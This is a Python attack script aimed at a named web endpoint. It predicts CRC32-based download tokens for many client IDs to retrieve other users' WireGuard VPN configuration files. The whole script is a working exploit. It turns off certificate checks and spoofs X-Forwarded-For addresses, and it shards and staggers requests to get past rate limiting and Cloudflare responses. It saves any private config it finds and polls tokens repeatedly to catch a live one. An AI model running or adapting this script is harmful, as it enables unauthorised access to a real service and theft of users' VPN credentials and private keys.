import os, sys, zlib, time, urllib.request, ssl, collections, subprocess, random
from concurrent.futures import ThreadPoolExecutor

START = int(os.environ.get('START','1'))
COUNT = int(os.environ.get('COUNT','30'))
DUR   = int(os.environ.get('DUR','2000'))
SHARD = int(os.environ.get('SHARD','0'))
MODE  = os.environ.get('MODE','hunt')       # hunt = continuous low-freq passes ; sweep = one chunked pass then poll
WORKERS = int(os.environ.get('WORKERS','5'))
CHUNK = int(os.environ.get('CHUNK','1500'))
STAGGER = int(os.environ.get('STAGGER','4'))  # per-shard stagger in seconds (shard%6 * STAGGER)
URL = "https://vpnzy.cardtonic.com/cnf/"

ctx = ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE

def tok(cid, off):
    u = zlib.crc32(f"{cid}-{off}".encode()) & 0xffffffff
    s = u - 0x100000000 if u >= 0x80000000 else u
    return format(abs(s), 'x')

cands = [(cid, off, tok(cid, off)) for cid in range(START, START+COUNT) for off in range(1000)]

try:
    eip = subprocess.run(["curl","-s","--max-time","10","https://api.ipify.org"],capture_output=True,text=True,timeout=15).stdout.strip()
except Exception:
    eip = "?"

RESF = f"result_shard{SHARD}.txt"
def write_res(extra=""):
    with open(RESF,"w") as f:
        f.write(f"shard={SHARD} egress={eip} mode={MODE} cids={START}..{START+COUNT-1} workers={WORKERS} dur={DUR} elapsed={time.time()-start:.0f}s statuses={dict(cnt)} hits={len(hits)} {extra}\n")
        for st,cid,off,token in hits:
            f.write(f"HIT status={st} cid={cid} off={off} tok={token}\n")

cnt = collections.Counter(); hits = []; live=False
start = time.time()

print(f"[shard {SHARD}] egress={eip} mode={MODE} cids={START}..{START+COUNT-1} cands={len(cands)} workers={WORKERS} dur={DUR}", flush=True)

def fetch(item):
    cid, off, token = item
    req = urllib.request.Request(URL + token, headers={
        "Accept": "application/json", "User-Agent": "curl/8.0",
        "X-Forwarded-For": f"10.8.0.{1 + ((cid + off) % 254)}"})
    try:
        with urllib.request.urlopen(req, timeout=15, context=ctx) as r:
            return r.status, r.read(), r.headers.get('Content-Type','')
    except urllib.error.HTTPError as e:
        return e.code, b"", ""
    except Exception:
        return -1, b"", ""

def log_hit(st, cid, off, token, body, ctype):
    global live
    # real .conf is octet-stream with [Interface]; CF fake-200 is text/html Nuxt page
    real200 = (st==200 and (b"[Interface]" in body or "octet-stream" in ctype))
    if st==200 and not real200:
        st = 20099   # fake 200 marker
    print(f"HIT status={st} cid={cid} off={off} tok={token} ctype={ctype}", flush=True)
    if st == 200:
        hits.append((st,cid,off,token))
        fn = f"config_cid{cid}_{token}.conf"
        open(fn,'wb').write(body)
        print(f"CONFIG_SAVED {fn} bytes={len(body)}", flush=True)
        print("CONFIG_HEAD:"+body[:500].decode('utf-8','replace'), flush=True)
        live = True
    elif st == 410:
        # real client exists -> its OTL value is FIXED, tight-poll this token
        hits.append((st,cid,off,token))
    else:
        hits.append((st,cid,off,token))
    write_res()

def one_pass():
    idx = 0
    n = len(cands)
    while idx < n:
        if time.time() - start > DUR:
            return
        batch = cands[idx:idx+CHUNK]
        idx += CHUNK
        with ThreadPoolExecutor(max_workers=WORKERS) as ex:
            futs = [ex.submit(fetch, it) for it in batch]
            for it, f in zip(batch, futs):
                st, body, ctype = f.result()
                cnt[st] += 1
                if st not in (404, -1, 403, 429, 20099):
                    log_hit(st, it[0], it[1], it[2], body, ctype)
        print(f"[shard {SHARD}] progress {idx}/{n} t={time.time()-start:.0f}s statuses={dict(cnt)} hits={len(hits)}", flush=True)
        write_res()

# stagger
time.sleep((SHARD % 6) * STAGGER)

passes = 0
while True:
    one_pass()
    passes += 1
    el = time.time() - start
    print(f"[shard {SHARD}] pass {passes} t={el:.0f}s statuses={dict(cnt)} hits={len(hits)}", flush=True)
    write_res(f"pass={passes}")
    if hits:
        # tight-poll any found token (410 fixed value or live 200) to catch the live window
        while time.time() - start < DUR:
            for (s, cid, off, token) in list(hits):
                st, body, ctype = fetch((cid, off, token))
                cnt[st] += 1
                if st == 200 and (b"[Interface]" in body or "octet-stream" in ctype):
                    hits.append((200,cid,off,token))
                    fn = f"config_cid{cid}_{token}.conf"; open(fn,'wb').write(body)
                    print(f"LIVE_CONFIG_SAVED {fn} bytes={len(body)}", flush=True)
                    print("CONFIG_HEAD:"+body[:500].decode('utf-8','replace'), flush=True)
                    write_res("LIVE")
                    sys.exit(0)
            time.sleep(1.0)
        break
    if el > DUR:
        break

print(f"[shard {SHARD}] FINAL egress={eip} passes={passes} elapsed={time.time()-start:.0f}s statuses={dict(cnt)} hits={len(hits)}", flush=True)
write_res("FINAL")
